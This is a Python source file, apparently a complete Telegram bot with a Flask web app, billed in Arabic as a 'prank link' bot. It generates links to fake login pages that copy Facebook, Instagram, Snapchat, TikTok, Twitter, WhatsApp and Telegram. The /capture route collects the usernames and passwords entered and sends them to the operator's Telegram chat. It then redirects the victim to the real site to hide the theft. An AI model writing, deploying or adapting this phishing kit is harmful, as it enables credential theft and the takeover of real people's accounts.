import os
import json
import base64
import threading
from datetime import datetime
from flask import Flask, request, render_template_string
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "ضع_التوكن_هنا")
bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

# أضفنا الرابط الحقيقي لكل منصة عشان يحول له بعد التسجيل
PLATFORMS = {
    "facebook":  {"name": "فيسبوك",   "color": "#1877f2", "bg": "#f0f2f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام", "color": "#e1306c", "bg": "#fafafa", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "real_url": "https://www.instagram.com"},
    "snapchat":  {"name": "سناب شات", "color": "#fffc00", "bg": "#fffc00", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "real_url": "https://web.snapchat.com"},
    "telegram":  {"name": "تيليجرام", "color": "#0088cc", "bg": "#f5f5f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "real_url": "https://web.telegram.org"},
    "tiktok":    {"name": "تيك توك",  "color": "#000000", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "real_url": "https://www.tiktok.com"},
    "twitter":   {"name": "تويتر",    "color": "#1da1f2", "bg": "#f5f8fa", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "real_url": "https://twitter.com"},
    "whatsapp":  {"name": "واتساب",   "color": "#25d366", "bg": "#ece5dd", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "real_url": "https://web.whatsapp.com"},
}

# ================= كود البوت =================
def encode_payload(page, victim, chat_id):
    data = {"page": page, "victim": victim, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try: return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except: return None

@bot.message_handler(commands=["start"])
def start(m):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    for key, info in PLATFORMS.items():
        kb.add(KeyboardButton(info["name"]))
    bot.send_message(m.chat.id,
        "🎭 <b>بوت الروابط المزحة</b>\n\nاختر المنصة من الأزرار تحت 👇\nبعدها اكتب اسم الشخص اللي بتمزح معه.",
        parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: any(p["name"] in m.text for p in PLATFORMS.values()))
def choose_platform(m):
    page = next((k for k, v in PLATFORMS.items() if v["name"] in m.text), None)
    if page:
        msg = bot.send_message(m.chat.id, f"✅ اخترت: <b>{PLATFORMS[page]['name']}</b>\n\n✏️ اكتب الآن <b>اسم الشخص</b>:", parse_mode="HTML")
        bot.register_next_step_handler(msg, ask_victim, page)
    else:
        bot.send_message(m.chat.id, "⚠️ اختر المنصة من الأزرار.")

def ask_victim(m, page):
    victim = m.text.strip()
    if len(victim) > 50:
        bot.send_message(m.chat.id, "⚠️ الاسم طويل جداً")
        return
    
    token = encode_payload(page, victim, m.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    link = f"{base_url}/p/{page}?t={token}"
    
    text = (f"🎭 <b>تم توليد الرابط!</b>\n\n"
            f"👤 الضحية: <b>{victim}</b>\n"
            f"📱 المنصة: <b>{PLATFORMS[page]['name']}</b>\n\n"
            f"🔗 <code>{link}</code>\n\n"
            f"📋 <b>انسخ الرابط وأرسله لصديقك</b>")
    
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=link))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: True)
def other(m):
    bot.send_message(m.chat.id, "استخدم /start لاختيار منصة 😄")

# ================= كود الموقع =================
# أضفنا رسالة الترحيب، والصفحة اللي تظهر بعد الكتابة
FAKE_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{{ platform }}</title>
<style>
  body{font-family:Arial,sans-serif;background:{{ bg }};display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0;padding:15px}
  .box{background:#fff;padding:35px 30px;border-radius:12px;box-shadow:0 4px 20px rgba(0,0,0,.15);width:100%;max-width:380px;text-align:center}
  .logo{width:60px;height:60px;margin-bottom:15px;object-fit:contain}
  h2{text-align:center;color:{{ color }};margin-bottom:10px;font-size:22px}
  .welcome{color:#666;font-size:14px;margin-bottom:25px;text-align:center}
  input{width:100%;padding:14px;margin:8px 0;border:1px solid #ccc;border-radius:8px;font-size:16px;box-sizing:border-box;text-align:right;direction:ltr}
  button{width:100%;padding:14px;margin-top:10px;border:none;border-radius:8px;background:{{ color }};color:{{ btn_text }};font-size:17px;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
  <img src="{{ logo }}" class="logo" alt="Logo">
  <h2>{{ platform }}</h2>
  <p class="welcome">مرحباً بك! يرجى تسجيل الدخول للمتابعة.</p>
  <form method="POST" action="/capture">
    <input type="hidden" name="t" value="{{ token }}">
    <input type="text" name="user" placeholder="البريد أو الهاتف أو اسم المستخدم" required>
    <input type="password" name="pass" placeholder="كلمة المرور" required>
    <button type="submit">تسجيل الدخول</button>
  </form>
</div>
</body>
</html>
"""

@app.route("/")
def home():
    return "Bot is running!", 200

@app.route("/p/<platform>")
def show_platform(platform):
    if platform not in PLATFORMS: return "Not Found", 404
    info = PLATFORMS[platform]
    btn_text = "#000" if platform == "snapchat" else "#fff"
    return render_template_string(FAKE_PAGE, platform=info["name"], color=info["color"], bg=info["bg"], btn_text=btn_text, logo=info["logo"], token=request.args.get("t", ""))

@app.route("/capture", methods=["POST"])
def capture():
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    
    msg = (f"🎭 <b>مزحة جديدة!</b>\n\n👤 الضحية: <b>{data.get('victim','?')}</b>\n📱 المنصة: <b>{page}</b>\n📝 كتب: <code>{user}</code>\n🔑 الباسوورد: <code>{pwd}</code>")
    target = data.get("chat_id")
    if target:
        try: bot.send_message(target, msg, parse_mode="HTML")
        except: pass
    
    # هذا هو السر: يرجعه للصفحة الحقيقية للمنصة بعد ما يكتب البيانات
    real_url = PLATFORMS.get(page, {}).get("real_url", "https://google.com")
    
    # يعرض له رسالة سريعة "جاري التحويل..." ثم يحوله
    return f"""
    <html dir="rtl">
    <head>
        <meta http-equiv="refresh" content="2;url={real_url}">
    </head>
    <body style="font-family:Arial;text-align:center;padding:50px;background:#fff;color:#333">
        <h2>تم تسجيل الدخول بنجاح ✅</h2>
        <p>جاري تحويلك إلى {PLATFORMS.get(page, {}).get('name', 'الصفحة')}...</p>
        <p style="font-size:12px;color:#888">إذا لم يتم تحويلك تلقائياً، اضغط <a href="{real_url}">هنا</a></p>
    </body>
    </html>
    """

# ================= التشغيل =================
def run_bot():
    bot.infinity_polling()

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
